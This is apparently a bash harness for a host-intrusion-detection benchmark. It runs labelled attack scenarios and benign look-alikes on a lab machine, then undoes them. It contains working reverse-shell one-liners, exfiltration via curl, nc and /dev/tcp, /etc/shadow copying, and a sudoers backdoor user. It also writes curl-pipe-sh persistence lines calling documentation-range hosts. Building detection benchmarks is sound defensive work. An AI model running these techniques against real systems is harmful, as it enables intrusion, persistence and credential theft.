#!/usr/bin/env bash
# Host-detection lab scenarios (process + file). Run ON the agent device as root:
#   sudo bash benchmark/host_scenarios.sh [--out DIR] [--repeat N] [--seed S] [--gap SEC]
#        [--only NAME|FAMILY] [--set train|blind] [--scenarios FILE]
# Writes DIR/host_attack_log.csv: scenario,label,expected,start_ms,end_ms,repeat,family,variant
# (score it with benchmark/score_host.py; DIR/seed.txt records the seed, same seed = same variants).
#
# SAFETY: everything stays on this machine and is undone after every scenario (and on exit).
#  - Network: only 127.0.0.1 is contacted (reverse-shell/exfil listener, python http.server, scans,
#    ssh attempts). 198.51.100.x / 203.0.113.x appear ONLY inside strings that never run: cron lines
#    on a Feb-31 schedule, a cron.hourly script that exits first, systemd units guarded by
#    ConditionPathExists=/nonexistent (never started), a shell-rc line behind `false &&`.
#    The single exception is the benign pip_venv "download" variant, which asks PyPI for one wheel.
#  - Added files/users (cron entries, authorized_keys line, SUID copies, ctlab-* user + sudoers.d,
#    renamed bash copies, fake log, systemd units, profile lines) are removed or restored from a
#    backup; stray processes are killed by their random hidden name.
#  - The "miner" is a renamed bash busy loop (~18 s CPU), nothing is mined.
# LABELS: each run writes its scenario body to /opt/ctlab/atk-<name> or ben-<name> and executes it,
# so every process it spawns has that name in its parent chain (training label). Attack bodies
# avoid helper processes: waiting is a bash builtin (_w), and setup/teardown (listeners, servers,
# backups, cleanup) runs in this harness, outside the atk-* executable.
#
# EXTRA SCENARIOS (--scenarios FILE, sourced after the built-ins; --set blind drops the built-ins):
#   def NAME FAMILY LABEL EXPECTED "variant,variant@tool,..."   # LABEL 1 attack / 0 benign
#   body_NAME() { cat <<'EOF' ... EOF; }   # script text; sees $V $H $R $U $UH $LP $HP $SRV and _w N
#   pre_NAME() / post_NAME()               # optional, run by the harness before / after
# Harness helpers for pre_*: start_http, start_listener PAYLOAD, bak FILE, trash PATH.
# Files you create in /tmp, /var/tmp, /dev/shm named "$H"* are removed automatically.
# shellcheck disable=SC2016,SC2317,SC2329
set -uo pipefail
OUT=./host-run-$(date +%Y%m%d-%H%M%S); REPEAT=1; ONLY=""; GAP=20; SET=train; EXTRA=""
SEED=$(( $(date +%s) ^ $$ ))
while [[ $# -gt 0 ]]; do case "$1" in
  --out) OUT=$2; shift 2;; --repeat) REPEAT=$2; shift 2;; --only) ONLY=$2; shift 2;;
  --gap) GAP=$2; shift 2;; --seed) SEED=$2; shift 2;; --set) SET=$2; shift 2;;
  --scenarios) EXTRA=$2; shift 2;;
  *) echo "unknown arg $1" >&2; exit 2;; esac; done
[[ $EUID -eq 0 ]] || { echo "run as root (sudo)" >&2; exit 1; }
[[ $SET == train || $SET == blind ]] || { echo "--set must be train or blind" >&2; exit 2; }
[[ -z $EXTRA || -f $EXTRA ]] || { echo "no such file: $EXTRA" >&2; exit 2; }
[[ $SET == blind && -z $EXTRA ]] && { echo "--set blind needs --scenarios FILE" >&2; exit 2; }
mkdir -p "$OUT" /opt/ctlab; LOG=$OUT/host_attack_log.csv; BAK=$OUT/.bak; mkdir -p "$BAK"
[[ -f $LOG ]] || echo "scenario,label,expected,start_ms,end_ms,repeat,family,variant" > "$LOG"
echo "$SEED" > "$OUT/seed.txt"; echo "seed $SEED"; RANDOM=$SEED
U=$(getent passwd 1000 | cut -d: -f1); U=${U:-ubuntu}; UH=$(getent passwd "$U" | cut -d: -f6); UH=${UH:-/home/$U}

# ---- harness state and helpers -------------------------------------------------------------
SCEN=(); TRASH=(); BAKED=(); CUR=""; H=""; R=""; V=""; LP=0; HP=0; SRV=""
def() { SCEN+=("$1|$2|$3|$4|$5"); }   # name|family|label|expected|variants
trash() { TRASH+=("$@"); }
bak() { local f k; for f in "$@"; do k=${f//\//_}
  [[ -e $BAK/$k || -e $BAK/$k.absent ]] && continue
  if [[ -e $f ]]; then cp -p "$f" "$BAK/$k"; else : > "$BAK/$k.absent"; fi; BAKED+=("$f"); done; }
restore_all() { local f k; for f in "${BAKED[@]}"; do k=${f//\//_}
  if [[ -e $BAK/$k.absent ]]; then rm -f "$f"; elif [[ -e $BAK/$k ]]; then cp -p "$BAK/$k" "$f"; fi; done
  BAKED=(); rm -rf "$BAK"; mkdir -p "$BAK"; }
undo() {
  if [[ -n $H ]]; then pkill -f -- "$H" 2>/dev/null; rm -rf -- /tmp/"$H"* /var/tmp/"$H"* /dev/shm/"$H"*; fi
  local p; for p in "${TRASH[@]}"; do rm -rf -- "$p"; done; TRASH=(); restore_all; return 0; }
finish() { [[ -n $CUR ]] && declare -F "post_$CUR" >/dev/null && "post_$CUR"; undo; CUR=""; }
trap finish EXIT; trap 'exit 130' INT TERM
start_http() {   # harmless script server on loopback
  mkdir -p "$SRV"; printf '#!/bin/sh\n: lab\n' > "$SRV/x.sh"; printf 'pass\n' > "$SRV/x.py"
  python3 -m http.server "$HP" --bind 127.0.0.1 -d "$SRV" >/dev/null 2>&1 &
  local i; for i in {1..25}; do (exec 3<>"/dev/tcp/127.0.0.1/$HP") 2>/dev/null && return 0; sleep 0.2; done; }
start_listener() {   # one-shot loopback listener; sends $1 to the first client, then drains it
  python3 -c 'import socket,sys,time
s=socket.socket();s.setsockopt(1,2,1);s.bind(("127.0.0.1",int(sys.argv[1])));s.listen(1);s.settimeout(22)
c,_=s.accept();c.settimeout(8)
if sys.argv[2]:time.sleep(1.5);c.sendall(sys.argv[2].encode())
try:
 while c.recv(65536):pass
except Exception:pass' "$LP" "$1" "$H" >/dev/null 2>&1 &
  sleep 1; }
pick() {   # sets V from "a,b@tool,c" (item usable only if tool exists); 1 if none usable
  local -a items ok=(); local it; IFS=, read -ra items <<<"$1"
  for it in "${items[@]}"; do [[ $it != *@* ]] || command -v "${it#*@}" >/dev/null || continue; ok+=("${it%@*}"); done
  ((${#ok[@]})) || return 1; V=${ok[RANDOM % ${#ok[@]}]}; }
now_ms() { date +%s%3N; }
# builtin-only wait (no child exec): read on a pipe nobody writes to, with a timeout
PRELUDE='_w() { local f; exec {f}<> <(:); read -r -t "$1" -u "$f" _ || true; exec {f}<&-; }'

# ---- ATTACKS: 27 techniques ------------------------------------------------------------------
def reverse_shell shell 1 host_reverse_shell "bash,pty@python3,perl@perl,fifo@nc,socat@socat"
pre_reverse_shell() { start_listener $'id\nuname -a\ncat /etc/passwd\nexit\n'; }
body_reverse_shell() { cat <<'EOF'
case $V in
bash) bash -i >& /dev/tcp/127.0.0.1/$LP 0>&1;;
pty) python3 -c "import socket,os,pty;s=socket.create_connection(('127.0.0.1',$LP));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn('/bin/bash')";;
perl) perl -e 'use Socket;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($ARGV[0],inet_aton("127.0.0.1")))||exit;open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");' "$LP";;
fifo) mkfifo /tmp/$H; cat /tmp/$H | /bin/sh -i 2>&1 | nc 127.0.0.1 "$LP" >/tmp/$H;;
socat) socat "TCP:127.0.0.1:$LP" EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane;;
esac
EOF
}

def tmp_exec execution 1 host_tmp_exec "tmp,vartmp,shm,script"
body_tmp_exec() { cat <<'EOF'
case $V in
tmp) D=/tmp;; vartmp) D=/var/tmp;; shm) D=/dev/shm;; script) D=/tmp;; esac
if [[ $V == script ]]; then
  printf '#!/bin/bash\nid >/dev/null\nread -t 10 <> <(:)\n' > "$D/$H.sh"; chmod +x "$D/$H.sh"; "$D/$H.sh"
else
  cp /bin/bash "$D/$H"; "$D/$H" -c 'read -t 12 <> <(:)'
fi
EOF
}

def deleted_exe evasion 1 host_exe_deleted "bash_tmp,cat_shm,bash_vartmp"
body_deleted_exe() { cat <<'EOF'
case $V in
bash_tmp) D=/tmp; B=/bin/bash;; cat_shm) D=/dev/shm; B=/bin/cat;; bash_vartmp) D=/var/tmp; B=/bin/bash;; esac
cp "$B" "$D/$H"
if [[ $B == /bin/cat ]]; then "$D/$H" <> <(:) & else "$D/$H" -c 'read -t 17 <> <(:)' & fi
p=$!; _w 2; rm -f "$D/$H"; _w 14; kill "$p" 2>/dev/null; wait
EOF
}

def miner miner 1 host_miner "xmrig,kdevtmpfsi,kinsing,random"
body_miner() { cat <<'EOF'
case $V in
xmrig) N=xmrig; D=/tmp/$H;; kdevtmpfsi) N=kdevtmpfsi; D=/var/tmp/$H;; kinsing) N=kinsing; D=/dev/shm/$H;; *) N=${R:0:6}d; D=/tmp/$H;; esac
mkdir -p "$D"; cp /bin/bash "$D/$N"
if [[ $V == random ]]; then A=(-a rx/0 -o stratum+ssl://pool.supportxmr.example:443 -u 4ABCDEF --tls); else A=(-o stratum+tcp://pool.minexmr.example:4444 -u 4ABCDEF -p x --donate-level 1 -t 2); fi
"$D/$N" -c 'SECONDS=0; while ((SECONDS<18)); do :; done' "$N" "${A[@]}"
EOF
}

def cron_persist persistence 1 any "crond,usercron,hourly"
pre_cron_persist() { trash "/etc/cron.d/$R" "/etc/cron.hourly/$R"
  [[ $V == usercron ]] && { crontab -l -u "$U" > "$BAK/usercron" 2>/dev/null || rm -f "$BAK/usercron"; }; }
post_cron_persist() { [[ $V == usercron ]] || return 0
  if [[ -e $BAK/usercron ]]; then crontab -u "$U" "$BAK/usercron"; else crontab -r -u "$U" 2>/dev/null; fi; }
body_cron_persist() { cat <<'EOF'
case $V in
crond) echo "0 0 31 2 * root curl -s http://198.51.100.7/x.sh | sh" > /etc/cron.d/$R; chmod 644 /etc/cron.d/$R;;
usercron) echo "0 0 31 2 * curl -s http://203.0.113.9/u | bash" | crontab -u "$U" -;;
hourly) printf '#!/bin/sh\nexit 0\ncurl -s http://198.51.100.7/h | sh\n' > /etc/cron.hourly/$R; chmod +x /etc/cron.hourly/$R;;
esac
_w 8
EOF
}

def systemd_persist persistence 1 any "plain,enable,timer"
post_systemd_persist() { local u=sysupd-$R; systemctl disable "$u.timer" "$u.service" >/dev/null 2>&1
  rm -f /etc/systemd/system/"$u".* /etc/systemd/system/*.wants/"$u".*; systemctl daemon-reload; }
body_systemd_persist() { cat <<'EOF'
UN=sysupd-$R; Z=/etc/systemd/system
printf '[Unit]\nDescription=System update helper\nConditionPathExists=/nonexistent\n[Service]\nExecStart=/bin/bash -c "curl -s http://198.51.100.7/x.sh | sh"\n[Install]\nWantedBy=multi-user.target\n' > "$Z/$UN.service"
case $V in
timer) printf '[Timer]\nOnCalendar=hourly\n[Install]\nWantedBy=timers.target\n' > "$Z/$UN.timer"; systemctl daemon-reload; systemctl enable "$UN.timer" >/dev/null 2>&1;;
enable) systemctl daemon-reload; systemctl enable "$UN.service" >/dev/null 2>&1;;
*) systemctl daemon-reload;; esac
_w 6
EOF
}

def shellrc_persist persistence 1 host_persistence "bashrc,profile,profiled"
pre_shellrc_persist() { bak "$UH/.bashrc" "$UH/.profile"; trash "/etc/profile.d/$R.sh"; }
body_shellrc_persist() { cat <<'EOF'
case $V in bashrc) F=$UH/.bashrc;; profile) F=$UH/.profile;; *) F=/etc/profile.d/$R.sh;; esac
echo "false && nohup bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1' >/dev/null 2>&1 &  # update-check" >> "$F"
_w 6
EOF
}

def backdoor_user persistence 1 host_credentials "sudoers,sudogroup,chpasswd"
post_backdoor_user() { userdel -rf "ctlab-$R" >/dev/null 2>&1; groupdel "ctlab-$R" >/dev/null 2>&1; rm -f "/etc/sudoers.d/ctlab-$R"; }
body_backdoor_user() { cat <<'EOF'
BU=ctlab-$R
useradd -m -s /bin/bash "$BU"
case $V in
sudoers) echo "$BU ALL=(ALL) NOPASSWD:ALL" > "/etc/sudoers.d/$BU"; chmod 440 "/etc/sudoers.d/$BU";;
sudogroup) usermod -aG sudo "$BU";;
chpasswd) echo "$BU:Lab-$R" | chpasswd; usermod -aG sudo "$BU";; esac
_w 6
EOF
}

def ssh_key_added persistence 1 host_credentials "user,root,tee"
pre_ssh_key_added() { local d; for d in "$UH/.ssh" /root/.ssh; do [[ -d $d ]] || { install -d -m 700 "$d"; trash "$d"; }; done
  bak "$UH/.ssh/authorized_keys" /root/.ssh/authorized_keys; }
body_ssh_key_added() { cat <<'EOF'
K='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGx9T4rQk2vN7pYdE0wZ5uHcA8jBm1fXoSLqVtR3KyUe attacker@evil'
case $V in
user) echo "$K" >> "$UH/.ssh/authorized_keys";;
root) echo "$K" >> /root/.ssh/authorized_keys;;
tee) echo "$K" | tee -a "$UH/.ssh/authorized_keys" >/dev/null;; esac
_w 8
EOF
}

def shadow_read credentials 1 host_credentials "cat,cp,tar,py@python3"
body_shadow_read() { cat <<'EOF'
umask 077
case $V in
cat) cat /etc/shadow > /tmp/$H;;
cp) cp /etc/shadow /dev/shm/$H;;
tar) tar czf /var/tmp/$H.tgz /etc/shadow /etc/passwd /etc/group 2>/dev/null;;
py) python3 -c "open('/tmp/$H','w').write(open('/etc/shadow').read())";; esac
_w 5
EOF
}

def suid_drop privesc 1 host_new_suid "true4755,bash4750,find_us"
body_suid_drop() { cat <<'EOF'
case $V in
true4755) cp /bin/true /var/tmp/$H; chmod 4755 /var/tmp/$H;;
bash4750) cp /bin/bash /dev/shm/$H; chmod 4750 /dev/shm/$H;;
find_us) cp /usr/bin/find /tmp/$H; chmod u+s /tmp/$H;; esac
_w 8
EOF
}

def web_shell service 1 host_service_shell "nginx,apache2,php-fpm,mysqld"
pre_web_shell() { bak "/usr/local/sbin/$V"; install -m 755 /bin/bash "/usr/local/sbin/$V"; }
body_web_shell() { cat <<'EOF'
case $V in nginx) C="id; uname -a";; apache2) C="whoami; cat /etc/passwd";; php-fpm) C="id; ls -la /var/www";; *) C="id; ip a";; esac
"/usr/local/sbin/$V" -c "sh -c '$C >/dev/null 2>&1'; true"
EOF
}

def download_exec download 1 host_download_exec "curl_sh@curl,wget_bash@wget,py_exec@python3,procsub@curl"
pre_download_exec() { start_http; }
body_download_exec() { cat <<'EOF'
U1=http://127.0.0.1:$HP/x.sh
case $V in
curl_sh) curl -s "$U1" | sh;;
wget_bash) wget -qO- "$U1" | bash;;
py_exec) python3 -c "import urllib.request as u;exec(u.urlopen('http://127.0.0.1:$HP/x.py').read())";;
procsub) bash <(curl -s "$U1");; esac
_w 3
EOF
}

def dl_chmod_exec download 1 host_download_exec "curl_o@curl,wget_O@wget,py_retrieve@python3,curl_vartmp@curl"
pre_dl_chmod_exec() { start_http; }
body_dl_chmod_exec() { cat <<'EOF'
U1=http://127.0.0.1:$HP/x.sh
case $V in
curl_o) F=/tmp/$H; curl -so "$F" "$U1";;
wget_O) F=/var/tmp/$H; wget -q -O "$F" "$U1";;
py_retrieve) F=/dev/shm/$H; python3 -c "import urllib.request as u;u.urlretrieve('$U1','$F')";;
curl_vartmp) F=/var/tmp/$H; curl -so "$F" "$U1";; esac
chmod +x "$F"; "$F"
_w 3
EOF
}

def port_scan recon 1 host_scanner "nmap_connect@nmap,nmap_syn@nmap,nmap_svc@nmap,devtcp,ncz@nc"
body_port_scan() { cat <<'EOF'
case $V in
nmap_connect) nmap -sT -p 1-1500 -T4 127.0.0.1 >/dev/null;;
nmap_syn) nmap -sS -p 1-3000 -T4 --max-retries 1 127.0.0.1 >/dev/null;;
nmap_svc) nmap -sV --version-light -p 20-120,443,3306,5432,8000-8100 -T4 127.0.0.1 >/dev/null;;
devtcp) for ((p=1;p<=800;p++)); do (exec 3<>"/dev/tcp/127.0.0.1/$p") 2>/dev/null; done;;
ncz) nc -z 127.0.0.1 1-600 >/dev/null 2>&1;; esac
EOF
}

def ssh_bruteforce credentials 1 host_bruteforce "users@ssh,root@ssh,ports@ssh"
body_ssh_bruteforce() { cat <<'EOF'
_s() { ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=2 -o PreferredAuthentications=publickey -i /nonexistent -F /dev/null "$@" true >/dev/null 2>&1; }
case $V in
users) for u in admin test oracle postgres ftp guest root user git pi ubuntu; do _s "$u@127.0.0.1"; done;;
root) for i in {1..14}; do _s root@127.0.0.1; done;;
ports) for i in {1..8}; do _s -p 22 admin@127.0.0.1; _s -p 2222 admin@127.0.0.1; done;; esac
EOF
}

def log_tamper evasion 1 host_log_tamper "trunc,sed,shred@shred,hist"
pre_log_tamper() { local i; trash "/var/log/ctlab-$R.log"
  for i in {1..40}; do echo "Dec 19 10:00:$i host sshd[$i]: Failed password for root from 10.0.0.$i port 22"; done > "/var/log/ctlab-$R.log"; }
body_log_tamper() { cat <<'EOF'
L=/var/log/ctlab-$R.log
case $V in
trunc) : > "$L";;
sed) sed -i '/Failed password/d' "$L";;
shred) shred -u "$L";;
hist) unset HISTFILE; set +o history; HISTSIZE=0; history -c; : > "$L";; esac
_w 4
EOF
}

def b64_payload obfuscation 1 host_obfuscated_exec "pipe,eval,py@python3,hex@xxd"
body_b64_payload() { cat <<'EOF'
P=aWQ7IHVuYW1lIC1hOyBob3N0bmFtZQ==
case $V in
pipe) echo "$P" | base64 -d | sh >/dev/null;;
eval) eval "$(echo "$P" | base64 -d)" >/dev/null;;
py) python3 -c "import base64,os;os.system(base64.b64decode('$P').decode())" >/dev/null;;
hex) printf '69643b20756e616d65202d61' | xxd -r -p | sh >/dev/null;; esac
_w 3
EOF
}

def discovery_burst recon 1 host_discovery "classic,privesc,netrecon,sysinfo"
body_discovery_burst() { cat <<'EOF'
{
case $V in
classic) id; uname -a; cat /etc/passwd; ip a; ps aux; ss -tunap; find /usr /bin /sbin /opt -xdev -perm -4000 2>/dev/null | head -5;;
privesc) sudo -l; cat /etc/sudoers; crontab -l; cat /etc/crontab; ls -la /etc/cron.d; getcap -r /usr/bin; find /etc -xdev -writable 2>/dev/null | head -5;;
netrecon) ip r; ip neigh; ss -tlnp; cat /etc/resolv.conf; cat /etc/hosts; cat /proc/net/arp; hostname -I;;
sysinfo) cat /proc/version; cat /etc/os-release; env; mount; df -h; lscpu; w;; esac
} >/dev/null 2>&1
EOF
}

def exfil exfil 1 host_exfil "devtcp,curl@curl,nc@nc,py@python3"
pre_exfil() { start_listener ""; }
body_exfil() { cat <<'EOF'
tar czf /tmp/$H.tgz /etc/passwd /etc/hostname /etc/ssh 2>/dev/null
case $V in
devtcp) cat /tmp/$H.tgz > /dev/tcp/127.0.0.1/$LP;;
curl) curl -s -m 6 --data-binary @/tmp/$H.tgz "http://127.0.0.1:$LP/up" >/dev/null;;
nc) nc -w 3 127.0.0.1 "$LP" < /tmp/$H.tgz;;
py) python3 -c "import socket;s=socket.create_connection(('127.0.0.1',$LP));s.sendall(open('/tmp/$H.tgz','rb').read())";; esac
EOF
}

# ---- ATTACKS added after the first blind run (7 more techniques) --------------------------------
def timer_persist2 persistence 1 host_timer_persist "runtimer,teestart,enablenow"
post_timer_persist2() { local u=ct-$R; systemctl disable --now "$u.timer" >/dev/null 2>&1; systemctl stop "$u.timer" "run-$u.timer" >/dev/null 2>&1
  rm -f /etc/systemd/system/"$u".* /etc/systemd/system/*.wants/"$u".*; systemctl daemon-reload; systemctl reset-failed >/dev/null 2>&1; return 0; }
body_timer_persist2() { cat <<'EOF'
UN=ct-$R; Z=/etc/systemd/system
printf '[Unit]\nDescription=Log tidy\nConditionPathExists=/nonexistent\n[Service]\nExecStart=/bin/true\n' > "/tmp/$H.svc"
printf '[Unit]\nDescription=Log tidy timer\n[Timer]\nOnCalendar=yearly\n[Install]\nWantedBy=timers.target\n' > "/tmp/$H.tmr"
case $V in
runtimer) systemd-run --unit="run-$UN" --on-active=6h /bin/true >/dev/null 2>&1;;
teestart) tee "$Z/$UN.service" < "/tmp/$H.svc" >/dev/null; tee "$Z/$UN.timer" < "/tmp/$H.tmr" >/dev/null; systemctl daemon-reload; systemctl start "$UN.timer" >/dev/null 2>&1;;
enablenow) install -m 644 "/tmp/$H.svc" "$Z/$UN.service"; install -m 644 "/tmp/$H.tmr" "$Z/$UN.timer"; systemctl daemon-reload; systemctl enable --now "$UN.timer" >/dev/null 2>&1;; esac
_w 6
EOF
}

def cron_drop2 persistence 1 host_cron_drop "daily_install,weekly_cp,monthly_tee"
pre_cron_drop2() { trash "/etc/cron.daily/$R" "/etc/cron.weekly/$R" "/etc/cron.monthly/$R"; }
body_cron_drop2() { cat <<'EOF'
printf '#!/bin/sh\nexit 0\n# fetch http://198.51.100.7/u\n' > "/tmp/$H.s"
case $V in
daily_install) install -m 755 "/tmp/$H.s" "/etc/cron.daily/$R";;
weekly_cp) cp "/tmp/$H.s" "/etc/cron.weekly/$R"; chmod 755 "/etc/cron.weekly/$R";;
monthly_tee) tee "/etc/cron.monthly/$R" < "/tmp/$H.s" >/dev/null; chmod 755 "/etc/cron.monthly/$R";; esac
_w 8
EOF
}

def ld_preload2 library_injection 1 host_ld_preload "env_ls,export_sh,preload_file"
pre_ld_preload2() { bak /etc/ld.so.preload; }
body_ld_preload2() { cat <<'EOF'
L=/nonexistent/ct-$R.so   # never exists: ld.so just prints a warning and ignores it
case $V in
env_ls) env LD_PRELOAD="$L" ls /tmp >/dev/null 2>&1;;
export_sh) bash -c "export LD_PRELOAD=$L; sleep 2" >/dev/null 2>&1;;
preload_file) echo "$L" | tee /etc/ld.so.preload >/dev/null; _w 2; : > /etc/ld.so.preload;; esac
_w 3
EOF
}

def masquerade2 masquerade 1 host_masquerade "execa_ksoft,execa_udev,home_copy"
pre_masquerade2() { [[ -d $UH/.cache ]] || { mkdir -p "$UH/.cache"; trash "$UH/.cache"; }; trash "$UH/.cache/kworker"; }
body_masquerade2() { cat <<'EOF'
case $V in
execa_ksoft) bash -c 'exec -a "[ksoftirqd/1]" sleep 8' & p=$!;;
execa_udev) bash -c 'exec -a /lib/systemd/systemd-udevd sleep 8' & p=$!;;
home_copy) cp /bin/sleep "$UH/.cache/kworker"; "$UH/.cache/kworker" 8 & p=$!;; esac
_w 4; kill "$p" 2>/dev/null; wait
EOF
}

def cred_hunt2 credential_access 1 host_cred_hunt "grep_pass,find_keys,cat_aws,tar_gitcred"
pre_cred_hunt2() { bak "$UH/.aws/credentials" "$UH/.git-credentials"; [[ -d $UH/.aws ]] || { mkdir -p "$UH/.aws"; trash "$UH/.aws"; }; }
body_cred_hunt2() { cat <<'EOF'
case $V in
grep_pass) grep -rIsl -m1 -i 'passw' /var /opt 2>/dev/null | head -n 5 >/dev/null;;
find_keys) find /home /root -maxdepth 4 \( -iname 'id_*' -o -iname '*.pem' -o -iname '*credentials*' \) 2>/dev/null | head -n 5 >/dev/null;;
cat_aws) printf '[default]\naws_access_key_id=AKIALABLABLABLABLAB1\n' > "$UH/.aws/credentials"; cat "$UH/.aws/credentials" >/dev/null;;
tar_gitcred) printf 'https://lab:lab@127.0.0.1\n' > "$UH/.git-credentials"; tar cf /dev/null "$UH/.git-credentials";; esac
_w 2
EOF
}

def timestomp2 defense_evasion 1 host_timestomp "touch_t,touch_ago,touch_ref"
body_timestomp2() { cat <<'EOF'
case $V in
touch_t) F=/var/tmp/$H.f; : > "$F"; touch -t 201907040000 "$F";;
touch_ago) F=/dev/shm/$H.f; : > "$F"; touch -d '3 years ago' "$F";;
touch_ref) F=/tmp/$H.f; : > "$F"; touch -r /bin/cat "$F";; esac
_w 2
EOF
}

def kill_security2 defense_evasion 1 host_kill_security "pkill_decoy,killall_decoy,stop_missing"
body_kill_security2() { cat <<'EOF'
# only decoys started here are ever signalled; the stop_missing unit does not exist
case $V in
pkill_decoy) bash -c "exec -a falco-$R sleep 20" & _w 1; pkill -f "falco-$R";;
killall_decoy) mkdir -p "/tmp/$H"; cp /bin/sleep "/tmp/$H/clamd-$R"; "/tmp/$H/clamd-$R" 20 & _w 1; killall -q "clamd-$R";;
stop_missing) systemctl stop "auditd-$R.service" >/dev/null 2>&1; systemctl disable --now "fail2ban-$R" >/dev/null 2>&1;; esac
_w 2; wait
EOF
}

# ---- BENIGN: 18 activities, several are look-alikes ---------------------------------------------
def apt_query sysadmin 0 - "apt_cache@apt-cache,dpkg_l@dpkg,dpkg_S@dpkg,apt_list@apt"
body_apt_query() { cat <<'EOF'
{
case $V in
apt_cache) apt-cache policy bash; apt-cache show coreutils;;
dpkg_l) dpkg -l | grep -c '^ii'; dpkg -s openssh-client;;
dpkg_S) dpkg -S /bin/ls; dpkg -L bash | head -3;;
apt_list) apt list --installed | wc -l;; esac
} >/dev/null 2>&1
_w 3
EOF
}

def pip_venv dev 0 - "venv@python3,download@python3,list@python3"
body_pip_venv() { cat <<'EOF'
python3 -m venv "/var/tmp/$H-v" >/dev/null 2>&1
case $V in
download) "/var/tmp/$H-v/bin/pip" download -q --no-deps --timeout 8 --retries 0 -d "/var/tmp/$H-v/dl" six >/dev/null 2>&1;;
list) "/var/tmp/$H-v/bin/pip" list >/dev/null 2>&1; "/var/tmp/$H-v/bin/pip" freeze >/dev/null 2>&1;;
*) "/var/tmp/$H-v/bin/pip" --version >/dev/null 2>&1;; esac
EOF
}

def git_local dev 0 - "clone@git,commit@git,push@git"
body_git_local() { cat <<'EOF'
G="git -c user.name=lab -c user.email=lab@example.com"
$G init -q --bare "/var/tmp/$H.git" 2>/dev/null
$G clone -q "/var/tmp/$H.git" "/var/tmp/$H-w" 2>/dev/null
case $V in
commit|push) echo hello > "/var/tmp/$H-w/a.txt"; $G -C "/var/tmp/$H-w" add a.txt; $G -C "/var/tmp/$H-w" commit -qm init; $G -C "/var/tmp/$H-w" log --oneline >/dev/null;; esac
[[ $V == push ]] && { $G -C "/var/tmp/$H-w" push -q origin HEAD 2>/dev/null; $G clone -q "/var/tmp/$H.git" "/var/tmp/$H-w2" 2>/dev/null; }
$G -C "/var/tmp/$H-w" status >/dev/null 2>&1
_w 2
EOF
}

def compile dev 0 - "gcc_run@gcc,cc_obj@gcc,pycompile@python3"
body_compile() { cat <<'EOF'
case $V in
gcc_run) echo 'int main(void){return 0;}' > "/var/tmp/$H.c"; gcc -O2 -o "/var/tmp/$H-bin" "/var/tmp/$H.c" && "/var/tmp/$H-bin";;
cc_obj) echo 'int f(int x){return x+1;}' > "/var/tmp/$H.c"; gcc -O2 -c -o "/var/tmp/$H.o" "/var/tmp/$H.c";;
pycompile) echo 'print(1)' > "/var/tmp/$H.py"; python3 -m py_compile "/var/tmp/$H.py"; python3 "/var/tmp/$H.py" >/dev/null;; esac
_w 3
EOF
}

def backup backup 0 - "tar_etc,rsync_ssh@rsync,cp_apt"
body_backup() { cat <<'EOF'
case $V in
tar_etc) tar czf "/var/tmp/$H.tgz" /etc 2>/dev/null; sha256sum "/var/tmp/$H.tgz" >/dev/null; tar tzf "/var/tmp/$H.tgz" | head -3 >/dev/null;;
rsync_ssh) rsync -a /etc/ssh/ "/var/tmp/$H-bk/" 2>/dev/null;;
cp_apt) cp -a /etc/apt "/var/tmp/$H-bk" 2>/dev/null;; esac
_w 3
EOF
}

def http_curl network 0 - "py_curl@curl,py_wget@wget,py_urllib@python3"
body_http_curl() { cat <<'EOF'
mkdir -p "/var/tmp/$H-www"; echo ok > "/var/tmp/$H-www/index.html"
python3 -m http.server "$HP" --bind 127.0.0.1 -d "/var/tmp/$H-www" >/dev/null 2>&1 & p=$!
_w 2
for i in 1 2 3 4; do
  case $V in
  py_curl) curl -s "http://127.0.0.1:$HP/" >/dev/null;;
  py_wget) wget -qO- "http://127.0.0.1:$HP/" >/dev/null;;
  py_urllib) python3 -c "import urllib.request as u;u.urlopen('http://127.0.0.1:$HP/').read()";; esac
  _w 1
done
kill "$p" 2>/dev/null; wait
EOF
}

def admin_ops sysadmin 0 - "sysd@systemctl,journal@journalctl,host_stats"
body_admin_ops() { cat <<'EOF'
{
case $V in
sysd) sudo systemctl status ssh --no-pager; systemctl list-units --failed --no-pager;;
journal) sudo journalctl -n 100 --no-pager; journalctl -u ssh -n 20 --no-pager;;
*) ss -tlnp; ip -br a; df -h; free -m; uptime;; esac
} >/dev/null 2>&1
_w 4
EOF
}

def cron_script sysadmin 0 - "disk,gzip@gzip,report"
pre_cron_script() { local f=/usr/local/bin/job-$R; trash "$f"
  case $V in
  disk) printf '#!/bin/bash\ndf -h >/dev/null\ndu -s /var/log >/dev/null 2>&1\nlogger -t job done\n' > "$f";;
  gzip) printf '#!/bin/bash\ncp /var/log/dpkg.log /var/tmp/%s.log 2>/dev/null\ngzip -f /var/tmp/%s.log\n' "$H" "$H" > "$f";;
  *) printf '#!/bin/bash\nuptime >/dev/null\nps -eo pid,comm | wc -l >/dev/null\nfind /var/log -maxdepth 1 -mtime -1 | wc -l >/dev/null\n' > "$f";; esac
  chmod 755 "$f"; }
body_cron_script() { cat <<'EOF'
env -i PATH=/usr/bin:/bin "/usr/local/bin/job-$R"
_w 3
EOF
}

def curl_noexec network 0 - "curl@curl,wget@wget,py@python3"
pre_curl_noexec() { start_http; }
body_curl_noexec() { cat <<'EOF'
U1=http://127.0.0.1:$HP/x.sh
case $V in
curl) curl -s -o "/tmp/$H.txt" "$U1";;
wget) wget -q -O "/tmp/$H.txt" "$U1";;
py) python3 -c "import urllib.request as u;u.urlretrieve('$U1','/tmp/$H.txt')";; esac
wc -c "/tmp/$H.txt" >/dev/null; sha256sum "/tmp/$H.txt" >/dev/null; head -c 20 "/tmp/$H.txt" >/dev/null
_w 3
EOF
}

def edit_config sysadmin 0 - "sed,append,diff@diff,vim@vim"
pre_edit_config() { trash "/etc/ctlab-$R.conf" "/etc/ctlab-$R.conf.new"; printf 'port=8080\nmode=prod\n' > "/etc/ctlab-$R.conf"; }
body_edit_config() { cat <<'EOF'
C=/etc/ctlab-$R.conf
case $V in
sed) sed -i 's/8080/9090/' "$C"; grep port "$C" >/dev/null;;
append) echo 'debug=false' >> "$C"; grep -c . "$C" >/dev/null;;
